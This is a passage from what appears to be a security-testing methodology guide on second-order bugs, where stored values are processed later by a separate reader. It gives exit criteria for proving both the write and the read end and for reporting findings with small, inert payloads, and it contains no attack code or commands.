evidence that joins the two requests. It never restates a class procedure.

## Exit criteria and summary

- Every storage field is tagged and the read-back recorded.
- The reader is named (role, renderer, worker or schedule) with timestamps at both ends.
- The trigger is proven or recorded as a reopen condition; a control travelled the path inert.
- The finding is routed to the class owner with both traffic refs bound.

A second-order bug is a gap in time between the hand that writes and the machine that reads. The
value survives because nothing on the write path owns the read path. Prove both ends, name the
reader, and keep the payload small: the evidence gets reported, not the blast radius.
